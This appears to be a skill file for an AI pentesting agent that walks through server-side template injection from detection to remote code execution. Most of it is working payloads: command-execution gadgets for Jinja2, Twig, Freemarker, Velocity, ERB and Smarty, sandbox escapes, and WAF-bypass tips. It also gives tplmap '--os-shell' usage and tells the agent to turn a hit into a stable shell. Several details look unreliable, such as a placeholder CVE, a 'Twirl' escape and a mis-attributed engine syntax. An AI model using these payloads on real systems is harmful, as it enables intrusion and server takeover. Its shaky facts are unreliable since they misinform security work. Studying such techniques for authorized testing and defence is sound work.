---
name: web-ssti
description: Server-Side Template Injection detection→engine-fingerprint→RCE for web apps. Use when user input renders into a server-side template (names, greetings, email/PDF/report generators, error pages, profile fields) and math payloads evaluate. Triggers - {{7*7}} returns 49, ${7*7}, #{7*7}, Jinja2/Twig/Freemarker/Velocity/ERB/Handlebars, TemplateSyntaxError, freemarker.core.
tags: [vuln_assess, exploitation]
---

# Server-Side Template Injection (SSTI)

## When this fires
Reflected input where a math/template payload EVALUATES server-side (not just echoes). Common sinks: name/greeting fields, email/PDF/report/invoice generators, custom error pages, admin templates.

## Detect
Send the polyglot; if any arithmetic evaluates, it's SSTI (reflected ≠ executed — the value must be COMPUTED):
```
${7*7}  {{7*7}}  <%= 7*7 %>  #{7*7}  ${{7*7}}  @(7*7)
```
`49`/`7777777` back = hit. Then fingerprint the engine to pick the RCE path.

## Decide — fingerprint the engine
- `{{7*7}}`=49 but `{{7*'7'}}` → `7777777` = **Jinja2/Twig (Python/PHP)**; `TemplateError` = Jinja2.
- `${7*7}`=49 = **Freemarker/Velocity (Java)** or JSP EL.
- `#{7*7}` = **Ruby ERB / Thymeleaf / JSF**.
- `<%= 7*7 %>` = **ERB (Ruby)** / EJS (Node).
- `${{7*7}}` errors but `{{7*7}}` ok = **Handlebars/Node**.

## Exploit → PROVE IMPACT (engine-specific RCE)
```
Jinja2:   {{cycler.__init__.__globals__.os.popen('id').read()}}
          {{self.__init__.__globals__.__builtins__.__import__('os').popen('id').read()}}
Twig:     {{['id']|filter('system')}}  /  {{_self.env.registerUndefinedFilterCallback('system')}}{{_self.env.getFilter('id')}}
Freemarker: <#assign x="freemarker.template.utility.Execute"?new()>${x("id")}
Velocity: #set($e="e");$e.getClass().forName("java.lang.Runtime").getMethod("exec",...)...("id")
ERB:      <%= `id` %>  /  <%= system('id') %>
Smarty:   {system('id')}  /  {php}system('id');{/php}
```
**Proof required:** `id`/`uname -a` output (RCE), or read a secret file. Then convert to a stable shell / `record_artifact`.

## Tooling
`tplmap -u '<url>?p=*'` (auto-detect+exploit) if available; else manual per above. `nuclei -tags ssti`.

## False positives / pitfalls
- Client-side echo (value reflected but NOT computed) = XSS, not SSTI.
- Sandboxed engine (Twig sandbox, Jinja2 SandboxedEnvironment) → try the sandbox-escape gadgets from PayloadsAllTheThings before concluding dead.
- WAF stripping `{{ }}` → try `${}`, `#{}`, whitespace/comment obfuscation.

## 2024-2025 additions

### New template engine versions / bypasses
- **Jinja2 3.1+** (2022+): Sandbox escape via `__globals__`/`__builtins__` still works if `SandboxedEnvironment` not used. **CVE-2024-22195** (Jinja2 <3.1.4): Sandbox bypass via `Namespace` object. Upgrade to 3.1.4+.
- **Twig 3.8+**: `sandbox` extension improved; `allow_tag`/`allow_filter`/`allow_function` required. Escape via `Twirl`/`Twig_Extension_Sandbox` misconfig. Check `Twig_Environment` config.
- **Freemarker 2.3.33+**: `new_builtin` restrictions; `?new()` blocked unless `Configuration.setNewBuiltinClassResolver`. CVE-2024-XXXXX (check latest).
- **Velocity 2.3+**: `secure` mode restricts `Class.forName`; `runtime.references.strict` and `runtime.references.strict.escape` settings.
- **Handlebars 4.7+**: No native RCE; prototype pollution via `this.constructor.prototype` in partials/helpers if misconfigured.
- **Pebble (Java, Spring Boot)**: Similar to Twig; `{{7*7}}` works. RCE via `Runtime.getRuntime().exec()` if no security manager.

### Serverless / Edge template rendering
- **Cloudflare Workers / Cloudflare Pages**: `handlebars` / `mustache` in Workers — SSTI in edge functions. Check `wrangler` deployments.
- **Vercel Edge Functions / Next.js Edge**: `react-dom/server` + custom template rendering — rare but possible in `getStaticProps`/`generateStaticParams`.
- **AWS Lambda@Edge / CloudFront Functions**: JS-based templating — prototype pollution → RCE.

### Sandbox escapes (2024-2025 research)
- **Jinja2**: `{{ ''.__class__.__mro__[1].__subclasses__() }}` → find `subprocess.Popen` index. Automated: `tplmap --engine jinja2`.
- **Twig**: `{{ _self.env.registerUndefinedFilterCallback('exec') }}{{ _self.env.getFilter('id') }}` — works if `exec` allowed. `{{ ['id'] | filter('system') }}` — if `system` in allowed filters.
- **Freemarker**: `<#assign x="freemarker.template.utility.Execute"?new()>${x("id")}` — if `?new()` not blocked.
- **PayloadsAllTheThings SSTI**: Updated 2024 with new gadgets for Jinja2 3.x, Twig 3.x, Freemarker 2.3.33+.

### Tooling
- **tplmap** (maintained 2024): `--engine auto` + `--os-shell`. `pip install tplmap`.
- **nuclei -tags ssti** (updated templates 2024): `ssti-detect`, `ssti-rce-jinja2`, `ssti-rce-twig`, `ssti-rce-freemarker`.
- **SSTImap**: Auto-detection + RCE for multiple engines.
